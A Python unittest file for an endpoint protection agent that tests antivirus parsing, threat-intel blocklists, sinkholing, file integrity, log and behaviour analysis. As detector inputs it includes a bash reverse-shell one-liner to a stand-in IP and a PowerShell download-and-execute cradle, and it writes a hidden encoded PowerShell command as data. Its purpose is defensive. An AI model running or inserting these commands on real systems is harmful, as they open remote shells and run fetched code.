"""Tests for the 2.6 protection engines: pure parsers and decision logic, no network or root."""
import gzip
import json
import os
import random
import tempfile
import unittest

from falconcore_agent import av, behavior, fim, logwatch, ml, reputation, response, rootcheck, threatintel


class TestClamAV(unittest.TestCase):
    def test_parse_clam_output(self):
        out = "/tmp/a/eicar.com: Eicar-Test-Signature FOUND\n/tmp/a/ok.txt: OK\n\n----------- SCAN SUMMARY -----------\n"
        self.assertEqual(av.parse_clam_output(out), [("/tmp/a/eicar.com", "Eicar-Test-Signature")])

    def test_parse_clam_output_path_with_colon_and_spaces(self):
        out = "/Users/x/My Files/a:b.exe: Win.Trojan.Agent-123 FOUND"
        self.assertEqual(av.parse_clam_output(out), [("/Users/x/My Files/a:b.exe", "Win.Trojan.Agent-123")])

    def test_parse_freshclam_output(self):
        out = "daily.cld database is up-to-date (version: 28208, sigs: 2075123, f-level: 90, builder: raynman)"
        self.assertEqual(av.parse_freshclam_output(out), "28208")
        self.assertIsNone(av.parse_freshclam_output("nothing here"))

    def test_detection_findings_and_run_record(self):
        f = av.detection_findings([("/x/eicar.com", "Eicar-Test-Signature")], "clamscan", "manual")[0]
        self.assertEqual((f.rule, f.severity), ("av.malware", "critical"))
        self.assertEqual(f.details["category"], "antivirus")
        rec = av.run_record({"kind": "custom", "startedAt": 0, "finishedAt": 5,
                             "detections": [("/x/eicar.com", "Eicar-Test-Signature")]})
        self.assertEqual(rec["detections"], 1)
        self.assertEqual(rec["details"]["samples"][0]["signature"], "Eicar-Test-Signature")
        self.assertEqual(rec["startedAt"], "1970-01-01T00:00:00Z")

    def test_changed_files_uses_ctime_and_mtime(self):
        with tempfile.TemporaryDirectory() as d:
            old, new = os.path.join(d, "old.txt"), os.path.join(d, "new.txt")
            for p in (old, new):
                open(p, "w").write("x")
            os.utime(old, (1_000_000, 1_000_000))
            scanner = av.AVScanner(state_path=os.path.join(d, "av.json"), roots=[d], full_roots=[d])
            got = scanner.changed_files(since=os.stat(new).st_mtime - 60, roots=[d])
            # old.txt has an old mtime but a fresh ctime (as after unzip), so both count
            self.assertIn(new, got)
            self.assertIn(old, got)


class TestThreatIntel(unittest.TestCase):
    FEED = """# comment
; also a comment
185.220.101.4
45.9.148.0/24 ; SBL123
10.0.0.0/8
0.0.0.0/0
{"cidr":"81.2.69.0/24","sblid":"SBL1"}
203.0.113.0/24
not an ip
"""

    def test_parse_feed_skips_private_and_huge(self):
        nets = [str(n) for n in threatintel.parse_feed(self.FEED)]
        self.assertEqual(nets, ["185.220.101.4/32", "45.9.148.0/24", "81.2.69.0/24"])  # TEST-NET counts as private

    def test_blocklist_match(self):
        bl = threatintel.Blocklist()
        for n in threatintel.parse_feed(self.FEED):
            bl.add(n, "feodo", "critical")
        self.assertEqual(bl.match("185.220.101.4")[:2], ("feodo", "critical"))
        self.assertEqual(bl.match("45.9.148.77")[2], "45.9.148.0/24")
        self.assertEqual(bl.match("::ffff:45.9.148.77")[0], "feodo")
        self.assertIsNone(bl.match("8.8.8.8"))
        self.assertIsNone(bl.match("192.168.1.1"))
        self.assertIsNone(bl.match("garbage"))

    def test_check_addresses_dedupes_per_ip_and_process(self):
        with tempfile.TemporaryDirectory() as d:
            ti = threatintel.ThreatIntel(d, feeds=[{"name": "feodo", "label": "Feodo Tracker", "url": "x", "severity": "critical"}])
            ti.list.add(threatintel.parse_feed("185.220.101.4")[0], "feodo", "critical")
            obs = [{"ip": "185.220.101.4", "port": 443, "pid": 10, "process": "evil"},
                   {"ip": "185.220.101.4", "port": 443, "pid": 10, "process": "evil"},
                   {"ip": "1.1.1.1", "port": 443}]
            fs = ti.check_addresses(obs, "connections")
            self.assertEqual(len(fs), 1)
            self.assertEqual(fs[0].rule, "intel.c2_callback")
            self.assertEqual(fs[0].details["remote_addr"], "185.220.101.4")
            self.assertIn("Feodo Tracker", fs[0].title)

    def test_windows_dnscache(self):
        text = "    Record Name . . . . . : evil.example\n    A (Host) Record . . . : 185.220.101.4\n"
        obs = threatintel.parse_windows_dnscache(text)
        self.assertEqual(obs[0]["ip"], "185.220.101.4")


class TestSinkhole(unittest.TestCase):
    def test_normalize_rule_refuses_unsafe(self):
        n = response.normalize_rule
        self.assertEqual(n({"kind": "domain", "value": "Evil.Example."})["value"], "evil.example")
        self.assertEqual(n({"kind": "ip", "value": "203.0.113.7"})["value"], "203.0.113.7")
        self.assertEqual(n({"kind": "ip", "value": "203.0.113.0/24"})["value"], "203.0.113.0/24")
        for bad in ({"kind": "domain", "value": "falconcore.io"}, {"kind": "domain", "value": "api.falconcore.io"},
                    {"kind": "domain", "value": "localhost"}, {"kind": "ip", "value": "127.0.0.1"},
                    {"kind": "ip", "value": "10.0.0.0/4"}, {"kind": "ip", "value": "169.254.1.1"},
                    {"kind": "ip", "value": "fe80::1"}, {"kind": "url", "value": "x"}, "nope"):
            self.assertIsNone(n(bad), bad)

    def test_render_hosts_is_idempotent_and_removable(self):
        base = "127.0.0.1 localhost\n::1 localhost\n"
        once = response.render_hosts(base, ["evil.example"])
        self.assertIn("0.0.0.0 evil.example", once)
        self.assertIn(response.BEGIN, once)
        self.assertEqual(response.render_hosts(once, ["evil.example"]), once)
        self.assertEqual(response.render_hosts(once, []), base)

    def test_nft_script_splits_families(self):
        s = response.nft_script(["203.0.113.7", "2001:db8::1"])
        self.assertIn("elements = { 203.0.113.7 }", s)
        self.assertIn("elements = { 2001:db8::1 }", s)
        self.assertTrue(s.startswith("table inet falconcore {}\ndelete table inet falconcore"))

    def test_local_blocks_expire(self):
        with tempfile.TemporaryDirectory() as d:
            sh = response.Sinkhole(os.path.join(d, "sinkhole.json"))
            sh.set_console_rules([{"id": "r1", "kind": "domain", "value": "evil.example"}])
            self.assertTrue(sh.add_local_block("203.0.113.9", 60, "ssh brute force"))
            now = __import__("time").time()
            self.assertEqual(len(sh.active_rules(now)), 2)
            self.assertEqual(len(sh.active_rules(now + 3601)), 1)


class TestFIM(unittest.TestCase):
    def test_diff(self):
        old = {"/etc/a": [1, 1, 0o100644, 0, "h1"], "/etc/b": [1, 1, 0o100644, 0, "h2"], "/etc/c": [1, 1, 0o100644, 0, "h3"]}
        new = {"/etc/a": [1, 2, 0o100644, 0, "hX"], "/etc/b": [1, 1, 0o100666, 0, "h2"], "/etc/d": [1, 1, 0o100644, 0, "h4"]}
        self.assertEqual([(c, p) for c, p, _, _ in fim.diff(old, new)],
                         [("modified", "/etc/a"), ("permissions", "/etc/b"), ("deleted", "/etc/c"), ("added", "/etc/d")])

    def test_monitor_baseline_then_changes(self):
        with tempfile.TemporaryDirectory() as d:
            watched = os.path.join(d, "w")
            os.mkdir(watched)
            p = os.path.join(watched, "conf")
            open(p, "w").write("one")
            mon = fim.IntegrityMonitor(os.path.join(d, "state.json"), paths=[watched])
            findings, rec = mon.run(now=1000)
            self.assertEqual((findings, rec["trigger"], rec["scanned"]), ([], "baseline", 1))
            open(p, "w").write("two!")
            open(os.path.join(watched, "new"), "w").write("x")
            mon2 = fim.IntegrityMonitor(os.path.join(d, "state.json"), paths=[watched])  # reloads the baseline
            findings, rec = mon2.run(now=5000)
            self.assertEqual(sorted(f.rule for f in findings), ["fim.added", "fim.modified"])
            self.assertTrue(all(f.details["category"] == "file_integrity" for f in findings))

    def test_bulk_change_collapses(self):
        with tempfile.TemporaryDirectory() as d:
            watched = os.path.join(d, "w")
            os.mkdir(watched)
            mon = fim.IntegrityMonitor(os.path.join(d, "s.json"), paths=[watched])
            mon.run(now=1)
            for i in range(fim.BURST + 5):
                open(os.path.join(watched, f"f{i}"), "w").write(str(i))
            findings, _ = mon.run(now=10_000)
            self.assertEqual([f.rule for f in findings], ["fim.bulk_change"])


class TestLogAnalysis(unittest.TestCase):
    def test_ssh_bruteforce_and_events(self):
        lines = [f"Dec 11 10:00:{i:02d} host sshd[1]: Failed password for invalid user admin{i % 3} from 203.0.113.5 port 22 ssh2"
                 for i in range(12)]
        lines += [
            "Dec 11 10:01:00 host sshd[2]: Accepted publickey for jon from 198.51.100.2 port 5000 ssh2",
            "Dec 11 10:02:00 host sudo:   mallory : user NOT in sudoers ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/sh",
            "Dec 11 10:03:00 host sudo:   bob : 3 incorrect password attempts ; TTY=pts/1",
            "Dec 11 10:04:00 host useradd[9]: new user: name=backdoor, UID=0, GID=0",
            "Dec 11 10:05:00 host usermod[9]: add 'backdoor' to group 'sudo'",
        ]
        findings, offenders = logwatch.analyze(lines, bruteforce_threshold=10, day="2026-12-11")
        rules = sorted(f.rule for f in findings)
        self.assertEqual(offenders, ["203.0.113.5"])
        self.assertEqual(rules, ["log.account_created", "log.admin_granted", "log.ssh_bruteforce", "log.ssh_login",
                                 "log.sudo_denied", "log.sudo_failure"])
        bf = next(f for f in findings if f.rule == "log.ssh_bruteforce")
        self.assertEqual(bf.details["failures"], 12)
        self.assertEqual(bf.details["users"], ["admin0", "admin1", "admin2"])

    def test_below_threshold_is_quiet(self):
        lines = ["sshd[1]: Failed password for root from 203.0.113.5 port 22 ssh2"] * 3
        self.assertEqual(logwatch.analyze(lines, bruteforce_threshold=10), ([], []))

    def test_windows_events(self):
        fail = "Event[{i}]:\n  Event ID: 4625\n  Account Name: -\n  Account Name: admin\n  Source Network Address: 203.0.113.8\n"
        text = "\n".join(fail.format(i=i) for i in range(10))
        text += "\nEvent[99]:\n  Event ID: 4720\n  Account Name: SYSTEM\n  Account Name: hacker\n"
        findings, offenders = logwatch.parse_windows_events(text, threshold=10, day="d")
        self.assertEqual(offenders, ["203.0.113.8"])
        self.assertEqual(sorted(f.rule for f in findings), ["log.account_created", "log.win_bruteforce"])


class TestRootcheck(unittest.TestCase):
    def test_hosts_hijack_ignores_sinkhole_block_and_blocks(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "hosts")
            open(p, "w").write("127.0.0.1 localhost\n0.0.0.0 ads.google.com\n6.6.6.6 update.microsoft.com\n"
                               "# >>> falconcore sinkhole x >>>\n9.9.9.9 www.apple.com\n# <<< falconcore sinkhole <<<\n")
            fs = rootcheck.check_hosts_file(p)
            self.assertEqual([f.details["domain"] for f in fs], ["update.microsoft.com"])

    def test_uid0(self):
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "passwd")
            open(p, "w").write("root:x:0:0:root:/root:/bin/bash\ntoor:x:0:0::/:/bin/sh\nbackdoor:x:0:0::/:/bin/sh\njon:x:1000:1000::/home/jon:/bin/bash\n")
            fs = rootcheck.check_uid0(p)
            self.assertEqual([f.details.get("user") for f in fs], ["backdoor"])  # toor is the BSD convention


class TestBehavior(unittest.TestCase):
    def test_reverse_shell_scores_high(self):
        score, sig = behavior.score_process("bash", "/bin/bash", ["bash", "-c", "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"],
                                            "python3", system="Linux", home="/home/u")
        self.assertIn("reverse_shell", sig)
        self.assertIn(behavior.severity_for(score), ("high", "critical"))

    def test_encoded_powershell_from_office(self):
        score, sig = behavior.score_process("powershell.exe", "C:/Windows/System32/WindowsPowerShell/v1.0/powershell.exe",
                                            ["powershell.exe", "-nop", "-w", "hidden", "-enc", "SQBFAFgA" * 20],
                                            "winword.exe", system="Windows", home="C:/Users/u")
        self.assertIn("encoded_payload", sig)
        self.assertIn("document_app_child", sig)
        self.assertIsNotNone(behavior.process_finding(1, "powershell.exe", "x", ["x"], "winword.exe", score, sig))

    def test_ordinary_process_is_quiet(self):
        score, sig = behavior.score_process("python3", "/usr/bin/python3", ["python3", "manage.py", "runserver"],
                                            "zsh", system="Linux", home="/home/u")
        self.assertEqual((score, sig), (0, []))
        self.assertIsNone(behavior.severity_for(score))

    def test_entropy(self):
        self.assertEqual(behavior.entropy(b"aaaa"), 0.0)
        self.assertGreater(behavior.entropy(os.urandom(65536)), 7.9)

    def test_ransomware_burst(self):
        with tempfile.TemporaryDirectory() as d:
            paths = []
            for i in range(40):
                p = os.path.join(d, f"doc{i}.docx.locked")
                open(p, "wb").write(os.urandom(8192))
                paths.append(p)
            w = behavior.RansomwareWatch()
            f = w.observe(paths, now=1000)
            self.assertIsNotNone(f)
            self.assertEqual((f.rule, f.severity), ("behavior.ransomware", "critical"))

    def test_normal_edits_are_quiet(self):
        with tempfile.TemporaryDirectory() as d:
            paths = []
            for i in range(40):
                p = os.path.join(d, f"notes{i}.txt")
                open(p, "w").write("hello world " * 200)
                paths.append(p)
            self.assertIsNone(behavior.RansomwareWatch().observe(paths, now=1000))


class TestReputation(unittest.TestCase):
    def test_static_signals(self):
        with tempfile.TemporaryDirectory() as d:
            dl = os.path.join(d, "Downloads")
            os.mkdir(dl)
            exe = os.path.join(dl, "invoice.pdf.exe")
            head = b"MZ" + b"\0" * 2000 + os.urandom(8000)
            open(exe, "wb").write(head)
            sig = reputation.static_signals(exe)
            self.assertIn("double_extension", sig)
            self.assertIn("executable_in_downloads", sig)
            self.assertIn("packed_or_encrypted", sig)
            ps = os.path.join(d, "run.ps1")
            open(ps, "w").write("IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')")
            self.assertIn("script_dropper", reputation.static_signals(ps))
            txt = os.path.join(d, "readme.txt")
            open(txt, "w").write("just text")
            self.assertEqual(reputation.static_signals(txt), [])

    def test_score_weights(self):
        self.assertEqual(reputation.score([]), 0)
        self.assertEqual(reputation.score(["virustotal_malicious"], vt_count=20), 95)
        low = reputation.score(["ml_malicious"], ml_prob=0.5, ml_threshold=0.5)
        high = reputation.score(["ml_malicious"], ml_prob=1.0, ml_threshold=0.5)
        self.assertEqual((low, high), (40, 75))

    def test_assess_offline_never_calls_network(self):
        with tempfile.TemporaryDirectory() as d:
            rep = reputation.Reputation(os.path.join(d, "cache.json"), vt_key="k", abusech_key="k", circl=True)
            rep.lookup = lambda *a, **k: (_ for _ in ()).throw(AssertionError("network lookup"))
            p = os.path.join(d, "x.txt")
            open(p, "w").write("hi")
            f, info = rep.assess(p, lookup=False)
            self.assertIsNone(f)
            self.assertEqual(len(info["sha256"]), 64)


class TestML(unittest.TestCase):
    def test_vector_shape_and_determinism(self):
        data = bytes(random.Random(1).getrandbits(8) for _ in range(5000)) + b"http://203.0.113.5/x C:\\Windows\\x MZ"
        v1 = ml.vector(ml.raw_features(data))
        v2 = ml.vector(ml.raw_features(data))
        self.assertEqual(len(v1), 696)
        self.assertEqual(v1, v2)
        self.assertAlmostEqual(sum(v1[7:263]), 1.0, places=5)  # byte histogram is normalised

    def test_tree_model_eval_and_load(self):
        # one stump: x[0] <= 0.5 (or NaN) -> -2.0 else +2.0
        data = {"trees": [[[0, 0.5, 1, 2, 0.0], [-1, 0, 0, 0, -2.0], [-1, 0, 0, 0, 2.0]]], "threshold": 0.7,
                "meta": {"dataset": "test"}}
        m = ml.TreeModel(data)
        self.assertLess(m.predict([0.1]), 0.2)
        self.assertGreater(m.predict([0.9]), 0.8)
        self.assertLess(m.predict([float("nan")]), 0.2)
        with tempfile.TemporaryDirectory() as d:
            p = os.path.join(d, "m.json.gz")
            with gzip.open(p, "wt") as f:
                json.dump(data, f)
            loaded = ml.TreeModel.load(p)
            self.assertEqual((loaded.threshold, loaded.meta["dataset"]), (0.7, "test"))
            self.assertIsNone(ml.TreeModel.load(os.path.join(d, "missing.json.gz")))


class TestBundledModel(unittest.TestCase):
    def test_model_ships_and_only_scores_trained_formats(self):
        m = ml.model()
        self.assertIsNotNone(m, "file_model.json.gz missing from the package")
        self.assertEqual(m.meta.get("dataset"), "EMBER2024")
        with tempfile.TemporaryDirectory() as d:
            macho, pe = os.path.join(d, "a.macho"), os.path.join(d, "a.exe")
            open(macho, "wb").write(b"\xcf\xfa\xed\xfe" + b"\0" * 4096)
            open(pe, "wb").write(b"MZ" + b"\0" * 4096)
            self.assertIsNone(ml.score_file(macho))
            self.assertTrue(0.0 <= ml.score_file(pe) <= 1.0)


if __name__ == "__main__":
    unittest.main()
